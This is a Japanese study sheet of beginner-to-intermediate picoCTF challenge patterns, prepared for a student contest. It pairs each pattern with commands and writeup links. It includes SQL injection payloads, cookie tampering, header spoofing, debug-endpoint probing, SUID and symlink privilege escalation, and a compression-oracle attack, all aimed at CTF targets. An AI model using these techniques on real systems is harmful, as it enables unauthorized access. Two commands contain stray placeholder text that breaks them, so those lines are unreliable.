# picoCTF（2019〜2026、picoGym）の初級〜中級の型

対象は 2026-11-29 の防衛省 U-25 学生大会（初級〜中級）の準備。既存カードの題名一覧（existing-titles.txt）と同じ型は省いた。既存の型を補うカードには、題名の末尾に「（補足: 既存「…」）」と書いた。

- 主な出典: Cajac/picoCTF-Writeups（年度ごと、picoGym 限定問題、Beginner picoMini 2022 を収録）。URL の頭は `https://github.com/Cajac/picoCTF-Writeups/blob/main/`。
- 環境の前提: tshark、exiftool、steghide、7z、gcc、gdb、pwntools、z3 は Linux のコンテナで使える。TSK、Volatility、Ghidra はないので、代わりの手段を書いた。
- flag の値は書いていない。

---

## Misc（General Skills）

### [Misc] 数値（2 進・8 進・10 進・16 進）と ASCII を行き来し、正確なバイトを nc に送る
- 見分け方: 「2 進で答えよ」「この数を 16 進に」。nc の出力が 10 進の数の羅列（1 行に 1 文字分）。「同じ文字を 1751 回送れ」「この 4 バイトをリトルエンディアンで」。
- 解法: 数の並びは `chr()` で文字に戻す。基数の変換は Python の `int(x, base)` と `format()` を使う。長い入力や制御文字を含む入力は手で打たず、Python で作って nc にパイプする。
- コマンドの要点:
  - `nc HOST PORT | python3 -c 'import sys;print("".join(chr(int(l)) for l in sys.stdin if l.strip().isdigit()))'`
  - `python3 -c 'print(chr(101)*1751)' | nc HOST PORT`
  - `python3 -c 'print(int("101010",2), hex(42), format(42,"08b"), bytes.fromhex("6f6c6c6548")[::-1])'`
- 落とし穴: 端末にコピペすると、長い入力や表示されない文字が壊れる。答えの書式（`0x` を付けるか、ゼロ埋めの桁数、大文字か小文字か）を問題文の例に合わせる。binhexa のようなビット演算の問答は、毎回出題が変わるので pwntools でまとめて自動化する。
- 出典:
  - picoCTF 2019 Bases / 2Warm: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/General_Skills/Bases.md
  - picoCTF 2021 Nice netcat...: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/General_Skills/Nice_netcat.md
  - picoCTF 2026 bytemancy 1: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2026/General_Skills/bytemancy_1.md

### [Misc] 大量のファイルや深いディレクトリから flag を探す（grep -r、find、strings）
- 見分け方: 大きな zip の中に何百ものファイルがある。`a/b/c/d/...` のように深くネストしている。テキストの中に flag が 1 行だけ混ざっている。画像やバイナリの中に平文の flag がある。
- 解法: 展開したら、まず flag の書式で再帰的に grep する。バイナリも対象にするため `-a` を付ける。ファイル名がヒントのときは find を使う。
- コマンドの要点:
  - `unzip -q big.zip -d out && grep -raoE 'picoCTF\{[^}]*\}' out`
  - `find out -iname '*flag*'`
  - `strings -a -n 6 file | grep -i pico`
- 落とし穴: `grep -r` は `-a` を付けないと、バイナリファイルの一致を「Binary file matches」としか表示しない。ネストを手で `cd` していくと時間を失う（Tab, Tab, Attack）。flag の一部が UTF-16 の場合は `strings -el` も試す。
- 出典:
  - picoGym First Find / Big Zip: https://github.com/Cajac/picoCTF-Writeups/blob/main/Challenge_Library_Exclusive/General_Skills/Big_Zip.md
  - picoCTF 2021 Tab, Tab, Attack: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/General_Skills/Tab_Tab_Attack.md
  - picoCTF 2022 Lookey here: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Forensics/Lookey_here.md

### [Misc] ssh / scp でサーバーに入り、ファイルを取ってくる（ポートの指定）
- 見分け方: 問題文に `ssh -p 51234 ctf-player@host` とパスワードがある。
- 解法: 入ったら `ls -la`、`cat`、`find / -name 'flag*' 2>/dev/null` で探す。手元で解析するファイルは scp で取ってくる。
- コマンドの要点:
  - `ssh -p PORT user@host`
  - `scp -P PORT user@host:~/file .`（scp ではポートの指定が大文字の `-P`）
  - パスワードを自動で入れたいときは pwntools の `ssh()`
- 落とし穴: ssh は `-p`、scp は `-P` で、取り違えやすい。初回の接続ではホスト鍵の確認に `yes` と答える。パスワードを打っても画面には何も出ない。インスタンスを起動し直すとポート番号が変わる。
- 出典:
  - picoCTF 2021 Magikarp Ground Mission: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/General_Skills/Magikarp_Ground_Mission.md
  - picoCTF 2024 Super SSH: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2024/General_Skills/Super_SSH.md

### [Misc] 配布された Python のパスワード検査を、候補の一覧や個人情報から作った辞書で総当たりする
- 見分け方: `level5.py` などのスクリプトと、ハッシュの値（`hash.txt`、`.hash.bin`）が配られる。スクリプトの中に候補の一覧がある。`dictionary.txt` や `userinfo.txt`（名前、誕生日、家族の名前）が付いている。
- 解法: 検査の関数を読み、同じハッシュの計算を自分のループで回す。候補がスクリプトの中にあれば、それを全部試す。個人情報が付いている場合は、名前と日付を組み合わせた辞書を作る（CUPP の代わりになる）。
- コマンドの要点:
  - `python3 -c 'import hashlib;t=open("hash.txt").read().strip();[print(w) for w in open("dict.txt").read().split() if hashlib.sha1(w.encode()).hexdigest()==t]'`
  - 組み合わせは `itertools.product(names, ["", "1990", "0101", "!"])` を連結し、大文字小文字の変種も加える。
- 落とし穴: 辞書の行末の改行を取り忘れる（`strip()` を使う）。比較するのが hexdigest か digest（生のバイト）かを確かめる。スクリプトの文字列を XOR で戻すだけで済む問題（PW Crack 1、2）もあるので、総当たりの前に検査の処理を読む。
- 出典:
  - Beginner picoMini 2022 PW Crack 3〜5: https://github.com/Cajac/picoCTF-Writeups/blob/main/Beginner_picoMini_2022/General_Skills/PW_Crack_5.md
  - picoCTF 2026 Password Profiler: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2026/General_Skills/Password_Profiler.md

### [Misc] 配布スクリプトを、正しい引数・パスワード・同じディレクトリで動かすだけ
- 見分け方: `ende.py`、`flag.txt.en`、`pw.txt` のような組み合わせが配られる。`runme.py` や `file-run1` のように、実行するだけで済むと題名が言っている。サーバーのコマンドが謎の名前（useless）で、`man` を読めと示唆している。
- 解法: スクリプトの usage や argparse を読み、要求どおりの引数で実行する。パスワードは標準入力に流し込む。見慣れないコマンドは `man CMD` や `CMD --help` で説明を読む（説明文に flag があることもある）。
- コマンドの要点:
  - `python3 ende.py -d flag.txt.en < pw.txt`
  - `chmod +x run && ./run Hello`
  - `man useless`
- 落とし穴: Python 2 用のスクリプトを 3 で動かすと、print や input の違いで落ちる。配布のバイナリは metis sandbox の中で動かし、ホストでは実行しない。カレントディレクトリに `flag.txt` がないと動かないスクリプトがある。
- 出典:
  - picoCTF 2021 Python Wrangling: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/General_Skills/Python_Wrangling.md
  - picoCTF 2022 file-run2: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Reverse_Engineering/file-run2.md
  - picoCTF 2023 useless: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2023/General_Skills/useless.md

### [Misc] ssh で入った後の定番の確認（sudo -l、cron、root が読むファイルをシンボリックリンクに替える）
- 見分け方: flag.txt が root しか読めない。「何かが定期的に動いている」「バナー」「時計」などの言葉がある。
- 解法: 次の順に確かめる。`sudo -l`（エディタや言語処理系を root で動かせるか）、`/etc/crontab` と `/etc/cron.d`、SUID ファイル、自分が書けるのに root が読むファイル。root のプロセスが自分の書けるパスのファイルを読んで表示する場合は、そのファイルを `/root/flag.txt` へのシンボリックリンクに置き換える。
- コマンドの要点:
  - `sudo -l; cat /etc/crontab; ls -la /etc/cron.d`
  - `find / -perm -4000 -type f 2>/dev/null`
  - `ln -sf /root/flag.txt ~/banner`（そのあと、表示する側を起動し直すか接続し直す）
- 落とし穴: cron 自体は動いていないことがあり（chrono）、設定ファイルを読むだけで答えが出る。sudo でエディタを使う方法は既存「ファイルを読める普通のコマンド」を参照する。
- 出典:
  - picoCTF 2023 chrono: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2023/General_Skills/chrono.md
  - picoCTF 2024 dont-you-love-banners: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2024/General_Skills/dont-you-love-banners.md
  - picoCTF 2026 SUDO MAKE ME A SANDWICH: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2026/General_Skills/SUDO_MAKE_ME_A_SANDWICH.md

### [Misc] 変換の手順が示された文字列を、Linux のテキスト処理コマンドで 1 段ずつ戻す（tr、rev、base64）
- 見分け方: nc の問答で「この文字列は rev → tr 'a-z' 'n-za-m' → base64 で作った。元に戻すコマンドを答えよ」のような出題が続く。パイプで出力を絞る問題（plumbing）もこの仲間。
- 解法: 変換を後ろから順に逆へたどる。`rev` と ROT13 は自分自身が逆変換になる。`tr` は 2 つの引数を入れ替えると戻る。大量の出力は `| grep pico` で絞る。
- コマンドの要点:
  - `echo S | base64 -d | tr 'n-za-mN-ZA-M' 'a-zA-Z' | rev`
  - `tr 'A-Za-z' 'N-ZA-Mn-za-m'`（ROT13）
  - `nc HOST PORT | grep -a pico`
- 落とし穴: 段を戻す順番を逆にしない。`tr -d` で消された文字は戻せないので、消された文字の候補を出題から読む。答えとしてコマンドそのものを求める問題では、サーバーが期待するとおりの書き方で答える。
- 出典:
  - picoCTF 2026 Undo: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2026/General_Skills/Undo.md
  - picoCTF 2019 plumbing: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/General_Skills/plumbing.md

---

## Web（Web Exploitation）

### [Web] flag が HTML・CSS・JS・robots.txt などに分割されている（宝探し型）
- 見分け方: 「Inspect」「Scavenger」「Includes」「Search source」「robots」などの題名。ページ自体には何もない。
- 解法: HTML のコメント、読み込まれる CSS と JS（minify されていれば整形して読む）、`robots.txt`、`.htaccess`、`.DS_Store`、ソースに出てくるパス（`/secret/hidden/...`）を順に取ってくる。断片は「part 1/3」の形で各所に散っている。data 属性や base64 の文字列も見る（WebDecode）。
- コマンドの要点:
  - `wget -q -r -np -k http://HOST/ -P site && grep -raoE 'picoCTF\{[^}]*\}|part|flag' site`
  - `for p in robots.txt .htaccess .DS_Store sitemap.xml; do curl -s http://HOST/$p; done`
  - minify された JS は `npx prettier` を使わず、`python3 -m jsbeautifier` か、ブラウザの devtools の `{}` 表示で整形する。
- 落とし穴: wget の再帰では、JS から動的に読むファイルや robots.txt に書かれた Disallow のパスは取れない。別途 curl で取る。`.DS_Store` などのファイル名の露出は既存のカード（465）を参照する。
- 出典:
  - picoCTF 2021 Scavenger Hunt: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Web_Exploitation/Scavenger_Hunt.md
  - picoCTF 2019 Insp3ct0r: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/Web_Exploitation/Insp3ct0r.md
  - picoCTF 2022 Secrets / Roboto Sans: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Web_Exploitation/Secrets.md

### [Web] Cookie の値を書き換える（連番、isAdmin=1、admin=True、base64、他人のセッション）
- 見分け方: ログインすると Cookie に `name=3`、`isAdmin=0`、`admin=False` が付く。base64 に見える値がある。他人のセッション ID を一覧で表示するページ（`/sessions`）がある。
- 解法: 値を推測しやすい方へ変える。連番なら総当たりし、真偽値なら反転させ、base64 なら復号して中身を変えて符号化し直す。セッション ID が漏れていれば admin の値に差し替える。
- コマンドの要点:
  - `for i in $(seq 0 40); do curl -s -b "name=$i" http://HOST/check | grep -o 'pico⟦answer:knowledge/reference/picoctf-patterns.md#1⟧]*}'; done`
  - `curl -s -b 'isAdmin=1' http://HOST/`
  - `echo VALUE | base64 -d`
- 落とし穴: 総当たりのときに、応答の差（長さ）を見ずに目で探すと見落とす。Flask の署名付き session は既存カード（477、539）、暗号化された Cookie のビット反転（More Cookies）は既存カード（CBC のビット反転）を参照する。
- 出典:
  - picoCTF 2021 Cookies: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Web_Exploitation/Cookies.md
  - picoCTF 2022 Power Cookie: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Web_Exploitation/Power_Cookie.md
  - picoCTF 2026 Old Sessions: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2026/Web_Exploitation/Old_Sessions.md

### [Web] 「このブラウザでしか見られない」→ HTTP ヘッダの要求を 1 つずつ満たす（補足: 既存「クライアントが送る値だけで決まるアクセス制御」）
- 見分け方: 「picobrowser でないと」「別のサイトから来た人だけ」「2018 年の人だけ」「追跡されたくない人だけ」「スウェーデンから」のような、段階的な文言。
- 解法: 文言ごとに、対応するヘッダを足す。User-Agent、Referer、Date、DNT: 1、X-Forwarded-For（その国の IP）、Accept-Language: sv-SE。応答が変わるたびに次の文言を読む。
- コマンドの要点:
  - `curl -s http://HOST/ -A picobrowser -e http://HOST/ -H 'Date: Mon, 1 Jan 2018 00:00:00 GMT' -H 'DNT: 1' -H 'X-Forwarded-For: 31.3.152.55' -H 'Accept-Language: sv-SE'`
- 落とし穴: ヘッダは前の段の分も残したまま送る。ブラウザの拡張で 1 つずつ変えるより、curl の 1 行に積み上げるほうが速い。
- 出典:
  - picoCTF 2019 picobrowser: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/Web_Exploitation/picobrowser.md
  - picoCTF 2021 Who are you?: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Web_Exploitation/Who_are_you.md

### [Web] サーバーがクライアントの計算した値や入力の欄を信じる（WebSocket の評価値、OTP の欄を消す）
- 見分け方: ゲームやチェスの評価値がブラウザで計算され、WebSocket で送られている（`eval 100`）。2 段階認証の OTP の画面がある。
- 解法: プロキシか devtools で、送られる値を極端な値に変える（`eval -99999`）。OTP は欄ごと消して送るか、空にするか、壊した値を送る。サーバーが値の有無を確かめているかを見る。
- コマンドの要点:
  - devtools のコンソールで、ページの送信関数を直接呼ぶ: `sendMessage("eval -99999")`
  - Python なら `websocket-client` で `ws=create_connection("ws://HOST/ws"); ws.send("eval -99999"); print(ws.recv())`
  - フォームの欄を消す: `curl -s -b COOKIE -d '' http://HOST/dashboard`
- 落とし穴: devtools の Network タブで WS のメッセージの形式（空白区切りか JSON か）を先に見る。勝敗の判定が符号のどちら向きかを確かめる（負けさせたいのか勝たせたいのか）。
- 出典:
  - picoCTF 2025 WebSockFish: https://mh4ck3r0n3.github.io/posts/2025/03/20/websockfish
  - picoCTF 2024 IntroToBurp: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2024/Web_Exploitation/IntroToBurp.md

### [Web] ログイン後のリダイレクトの途中のページに、flag の断片がある
- 見分け方: ログインすると一瞬だけ別の URL を経由してホームに着く。途中の URL に `id=` と base64 らしい値が付いている。
- 解法: リダイレクトを自動で追わずに、途中の応答を 1 つずつ読む。各段の id を base64 で復号してつなぐ。
- コマンドの要点:
  - `curl -s -i -d 'username=test&password=test!' http://HOST/login`（`-L` を付けない）
  - `curl -s -L -v ... 2>&1 | grep -i location`
  - devtools の Network で「Preserve log」をオンにする。
- 落とし穴: ブラウザは JS や meta refresh のリダイレクトを即座にたどるので、Location ヘッダだけでなく本文の `window.location` や `<meta http-equiv=refresh>` も読む。
- 出典:
  - picoCTF 2023 findme: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2023/Web_Exploitation/findme.md

### [Web] API ドキュメントやデバッグ用のエンドポイント（/heapdump、/api-docs、/actuator）から秘密を取る
- 見分け方: サイトに「API Documentation」へのリンクがある（Swagger UI）。Node.js や Spring で作られている。
- 解法: ドキュメントに載っている、開発やデバッグ向けのエンドポイントを直接叩く。メモリのダンプであれば、grep で flag の書式を探す。
- コマンドの要点:
  - `curl -s http://HOST/heapdump | grep -aoE 'picoCTF\{[^}]*\}'`
  - `for p in api-docs swagger.json openapi.json actuator actuator/env actuator/heapdump debug; do echo $p; curl -s -o /dev/null -w '%{http_code}\n' http://HOST/$p; done`
- 落とし穴: ダンプは数十 MB の JSON になるので、ブラウザで開くと固まる。curl でファイルに保存してから grep する。
- 出典:
  - picoCTF 2025 head-dump: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2025/Web_Exploitation/head-dump.md

### [Web] サーバーが入力を変換してから SQL に入れる（ROT13 など）→ ペイロードを先に逆変換して送る（補足: 既存「ログインフォームの SQLi」）
- 見分け方: `' OR 1=1--` が効かない。`debug=1` の隠し欄を有効にすると、実行される SQL が表示され、自分の入力が ROT13 などに化けている。
- 解法: 表示された SQL で変換の種類を特定し、変換を通った後に目的の文字列になるように送る。ROT13 なら `' OR 1=1--` を ROT13 して `' BE 1=1--` を送る。
- コマンドの要点:
  - `curl -s -d "password=' BE 1=1--&debug=1" http://HOST/login.php`
  - `python3 -c 'import codecs;print(codecs.encode("'"'"' OR 1=1--","rot13"))'`
- 落とし穴: 隠しの `debug` 欄は HTML のソースを読まないと気づかない。More SQLi（2023）のように、エラー時に SQL 文を表示するページもあるので、まず SQL 文を見られる手段を探す。
- 出典:
  - picoCTF 2019 Irish-Name-Repo 3: https://mh4ck3r0n3.github.io/posts/2025/03/01/irish-name-repo-3
  - picoCTF 2019 Irish-Name-Repo 2: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/Web_Exploitation/Irish-Name-Repo_2.md
  - picoCTF 2023 More SQLi: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2023/Web_Exploitation/More_SQLi.md

---

## Crypto

### [Crypto] 数の列を「mod m の剰余」や「mod m の逆元」で 0〜36 の表に引く（basic-mod）
- 見分け方: 暗号文が空白区切りの大きな整数の列。問題文に「mod 37」「mod 41 の逆元」「0-25 は A-Z、26-35 は 0-9、36 は _」のような表がある。
- 解法: 問題文の表を作り、各数に `x % m`（または `pow(x % m, -1, m)`）を当てて文字に引く。逆元の結果が 1 始まりか 0 始まりかは表で確かめる。
- コマンドの要点:
  - `python3 -c 'T="ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_";print("".join(T[x%37] for x in map(int,open("c").read().split())))'`
  - 逆元版: `T[pow(x%41,-1,41)-1]`
- 落とし穴: 表が 0 始まりか 1 始まりかで 1 文字ずれる。`pow(a, -1, m)` は Python 3.8 以降でしか使えない。
- 出典:
  - picoCTF 2022 basic-mod1: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Cryptography/basic-mod1.md
  - picoCTF 2022 basic-mod2: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Cryptography/basic-mod2.md

### [Crypto] 1 文字ずらしの暗号は全シフトを並べる（Caesar、ROT13、ROT47、A1Z26）
- 見分け方: `cvpbPGS{...}` のように、`{}` と `_` の位置がそのまま残っている。数字だけの列（16 9 3 15 …）なら A1Z26。記号を含めてずれているなら ROT47。
- 解法: 26 通りのシフトを全部出し、`pico` を含む行を選ぶ。数字の列は 1=A に置き換える。ROT47 は `!`〜`~` の 94 文字の範囲で回す。
- コマンドの要点:
  - `for i in $(seq 0 25); do python3 -c "import sys;s=sys.argv[1];print($i,''.join(chr((ord(c)-97+$i)%26+97) if c.islower() else chr((ord(c)-65+$i)%26+65) if c.isupper() else c for c in s))" 'CIPHER'; done | grep -i pico`
  - ROT47: `tr '!-~' 'P-~!-O'`
- 落とし穴: `{}` の中身だけが暗号化されていて、`picoCTF` の部分が平文のことがある（caesar 2019）。その場合は、英単語として読めるシフトを選ぶ。The Numbers（2019）は flag の書式も数に変わっているので、`{` と `}` を数のまま残して戻す。
- 出典:
  - picoCTF 2019 caesar: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/Cryptography/caesar.md
  - picoCTF 2019 The Numbers: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/Cryptography/The_Numbers.md
  - picoCTF 2021 Mod 26: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Cryptography/Mod_26.md

### [Crypto] 小文字 16 文字（a〜p）の自作 base16 に Caesar を重ねたもの（New Caesar 型）
- 見分け方: 暗号文が `a`〜`p` の 16 種類の文字だけでできていて、長さが偶数。配布のコードで、各バイトを上下 4 ビットに分け、`ALPHABET[nibble]` にしている。
- 解法: 2 文字で 1 バイトに戻す前に、シフトの量（鍵）を 16 通り総当たりする。各候補を 1 バイトずつ組み立てて、表示可能な ASCII になるものを選ぶ。
- コマンドの要点:
  - `A="abcdefghijklmnop"; for k in range(16): u="".join(A[(A.index(c)-k)%16] for c in ct); print(k, bytes(A.index(u[i])*16+A.index(u[i+1]) for i in range(0,len(u),2)))`
- 落とし穴: 鍵が文字列のとき、実際に効くのは 1 文字目だけ、という実装が多い。鍵の長さは配布のコードの assert で確かめる。New Vignere（2021）は鍵が複数の文字なので、位置ごとに 16 通りを試し、表示可能な ASCII になる組を残す。
- 出典:
  - picoCTF 2021 New Caesar: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Cryptography/New_Caesar.md

### [Crypto] 長い鍵の OTP が一周して再利用される → 入力を詰めて巻き戻し、暗号文を送り返す
- 見分け方: サーバーが「暗号化された flag」を表示したあと、任意の入力を同じ鍵ストリームで XOR してくれる。ソースに `KEY_LEN = 50000` と、鍵の位置が `% KEY_LEN` で巻き戻る処理がある。
- 解法: 鍵の位置が先頭に戻るまで、`KEY_LEN − len(flag)` バイトの詰め物を送る。次に暗号化された flag そのものを送ると、同じ鍵バイトで XOR され、平文が返ってくる。
- コマンドの要点:
  - pwntools で `for _ in range(n): r.sendlineafter(b"?", b"a"*chunk)` で詰め、最後に `bytes.fromhex(enc_flag)` を送る。返った 16 進を `unhex`。
- 落とし穴: 1 回の入力の長さに上限がある（数千バイト）ので、分けて送る。改行が鍵の位置を消費するかどうかをソースで確かめる。応答が遅いと時間切れで切られるので、ログの出力を減らす。
- 出典:
  - picoCTF 2021 Easy Peasy: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Cryptography/Easy_Peasy.md

### [Crypto] 圧縮してから暗号化するオラクル → 圧縮後の長さで 1 文字ずつ当てる（CRIME）
- 見分け方: サーバーが「flag + 入力」を zlib で圧縮してから、ストリーム暗号で暗号化し、暗号文（またはその長さ）を返す。
- 解法: 既知の接頭辞（`picoCTF{`）に候補の 1 文字を足して送る。正しい文字のときは、flag と重なる部分が長くなるので、圧縮後の長さが最短になる。最短の候補が複数あるときは、さらに 2 文字先まで試すか、詰め物を足して差を出す。
- コマンドの要点:
  - `for c in charset: r.sendline(known+c); L[c]=len(recv_ct()); best=[c for c in L if L[c]==min(L.values())]`
- 落とし穴: 同じ長さの候補が複数出やすい（ハフマン符号のビット単位の差が、バイトに丸められて消える）。候補を枝として残す探索にする。サーバーがすぐ切断するので、接続し直しを組み込む。
- 出典:
  - picoCTF 2021 Compress and Attack: https://pwnthenope.github.io/writeups/2021/03/30/compress_and_attack.html
  - 同上（別解）: https://adi7312.github.io/ctfs/picoCTF%20-%20Compress%20and%20Attack

### [Crypto] RSA の基本計算をクイズ形式で答える（n、φ、d、c、m を順に求める）
- 見分け方: nc で「p と q が与えられる。n は？」「e と φ から d は？」のような問答が続き、「この問題は解けるか（Y/N）」とも聞かれる。
- 解法: 各問いに対応する式を Python で計算する。n=p·q、φ=(p−1)(q−1)、d=pow(e,-1,φ)、c=pow(m,e,n)、m=pow(c,d,n)。p か q しかない問いは、n をその素数で割る。解けない問い（n だけで素因数が分からない）には N と答える。最後に得た m を `long_to_bytes` する。
- コマンドの要点:
  - `python3 -c 'from Crypto.Util.number import long_to_bytes as l;p,q,e,c=...;n=p*q;d=pow(e,-1,(p-1)*(q-1));print(l(pow(c,d,n)))'`
- 落とし穴: 問題ごとに与えられる値の組み合わせが違うので、手で計算すると取り違える。値を変数に取り込む小さなスクリプトを用意しておく。素因数分解の手法そのものは既存カード（46、47 など）を参照する。
- 出典:
  - picoCTF 2019 rsa-pop-quiz: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/Cryptography/rsa-pop-quiz.md
  - picoCTF 2021 Mind your Ps and Qs: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Cryptography/Mind_your_Ps_and_Qs.md

### [Crypto] 座標の列を地名に直し、頭文字をつなぐ（Mr-Worldwide 型）
- 見分け方: 暗号文が `(35.028309, 135.753082)` のような緯度経度の組の並びで、`{}` と `_` がそのまま残っている。
- 解法: 各座標を地図で引き、その場所の都市名（または地区名）の頭文字を並べる。
- コマンドの要点: 地図のサービスに座標をそのまま入れる。数が多いときは、オフラインの都市データベース（GeoNames の cities1000）から最寄りの都市を Python で引く。
- 落とし穴: 国の名前、都市の名前、区の名前のどれの頭文字を使うかで答えが変わる。英語の表記を使う（例: 京都は Kyoto）。
- 出典:
  - picoCTF 2019 Mr-Worldwide: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/Cryptography/Mr-Worldwide.md

### [Crypto] 2 枚のノイズ画像を「足して」重ねる（視覚暗号）（補足: 既存「2 つの画像を XOR や差分で比べる」）
- 見分け方: ランダムな点に見える同じ大きさの画像が 2 枚ある。XOR しても何も見えない。
- 解法: 画素ごとに加算し、255 で切る（または、どちらかが白なら白にする OR）。XOR、AND、OR、加算の 4 通りを全部出して見比べる。
- コマンドの要点:
  - `python3 -c 'from PIL import Image,ImageChops as C;a=Image.open("1.png").convert("RGB");b=Image.open("2.png").convert("RGB");C.add(a,b).save("add.png");C.logical_xor(a.convert("1"),b.convert("1")).save("xor.png")'`
- 落とし穴: 加算すると文字が白一色に近くなって読みにくいことがある。そのときは、白でない画素だけを黒く塗る後処理をする。
- 出典:
  - picoCTF 2021 Pixelated: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Cryptography/Pixelated.md

### [Crypto] 配布の自作暗号のコードを、段の順を逆にして書き直す（補足: 既存「可逆な変換を逆向きにたどる」）
- 見分け方: `encrypt.py` と暗号文が配られる。中身は、小さい数の Diffie-Hellman で作った鍵、鍵を逆順にした XOR、文字の差分（C3）、3 文字ずつの回転（transposition-trial）など、易しい段の組み合わせ。
- 解法: 関数を上から読み、各段の逆関数を書いて下から当てる。鍵が小さい数から決まるなら、その計算を写して同じ鍵を作る。暗号文の値をスクリプトにそのまま貼り、逆関数を通す。
- コマンドの要点: 配布コードをコピーし、`encrypt` の各行を逆順にした `decrypt` を書く。逆関数の正しさは、自分で作った平文で `decrypt(encrypt(x)) == x` を確かめてから、本番の暗号文に当てる。
- 落とし穴: 加算や減算の段では、`% 256` や `% len(alphabet)` を付け忘れる。DH の段は、p と g が小さければ秘密指数は不要で、与えられた値から共有鍵を直接計算できることが多い。
- 出典:
  - picoCTF 2024 Custom encryption: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2024/Cryptography/Custom_encryption.md
  - picoCTF 2024 C3: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2024/Cryptography/C3.md
  - picoCTF 2022 transposition-trial: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Cryptography/transposition-trial.md

---

## Rev（Reverse Engineering）

### [Rev] 配布されたアセンブリ（.S）の関数が返す値を答える → 自分でアセンブルして動かす
- 見分け方: 配布物が `.S` のテキストだけ（asm1〜4、ARMssembly 0〜4、Bit-O-Asm 1〜4）。「引数 0x6fa、0x5 のときの戻り値は」「最後の eax の値は」と聞かれる。
- 解法: 手で追うより、アセンブルして C の main から呼ぶほうが確実。x86 は `gcc -m32` で、ARM64 はクロスの gcc と qemu-user で動かす。短い断片なら、mov と add を目で追ってもよい。
- コマンドの要点:
  - `gcc -m32 -c asm1.S -o a.o && echo 'int asm1(int);int main(){printf("%#x\n",asm1(0x6fa));}' > m.c && gcc -m32 m.c a.o -o r && ./r`
  - ARM64: `aarch64-linux-gnu-gcc -static chall.S m.c -o r && qemu-aarch64 ./r 1 2`
- 落とし穴: Intel 記法か AT&T 記法かで、オペランドの順番が逆になる。答えの書式（ARMssembly は 8 桁の小文字の 16 進、`pico⟦answer:knowledge/reference/picoctf-patterns.md#2⟧` の形）を問題文で確かめる。`.S` の中のラベル名（asm1）を、C 側の宣言と合わせる。
- 出典:
  - picoCTF 2019 asm1: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/Reverse_Engineering/asm1.md
  - picoCTF 2021 ARMssembly 1: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Reverse_Engineering/ARMssembly_1.md
  - picoGym Bit-O-Asm-4: https://github.com/Cajac/picoCTF-Writeups/blob/main/Challenge_Library_Exclusive/Reverse_Engineering/Bit-O-Asm-4.md

### [Rev] GDB で、ある時点のレジスタやメモリの値を読んで答える
- 見分け方: 「main の終わりで eax に入っている値を 10 進で」「この関数の前後で、この番地の 4 バイトは」（GDB baby step 1〜4）。「GDB で動かせば flag が出る」（GDB Test Drive）。
- 解法: 該当の命令に break を置いて実行し、`p $eax` や `x/4xb ADDR` で読む。sleep などで止まる処理は、break を置いてから `jump` で飛ばす。
- コマンドの要点:
  - `gdb -q -batch -ex 'b *main+59' -ex r -ex 'p $eax' ./debugger0_a`
  - `gdb -q -batch -ex 'starti' -ex 'disas main' ./bin`（PIE で番地が決まってから逆アセンブルする）
  - `x/s $rdi`、`x/4wx $rbp-0x10`
- 落とし穴: 答えの書式が 10 進か 16 進かを取り違える。PIE のバイナリでは、実行前の `disas` で出る番地が実行時と違うので、`b *main+オフセット` の形で置く。配布のバイナリは metis sandbox の中で動かす。
- 出典:
  - picoGym GDB baby step 2: https://github.com/Cajac/picoCTF-Writeups/blob/main/Challenge_Library_Exclusive/Reverse_Engineering/GDB_baby_step_2.md
  - picoGym GDB baby step 4: https://github.com/Cajac/picoCTF-Writeups/blob/main/Challenge_Library_Exclusive/Reverse_Engineering/GDB_baby_step_4.md
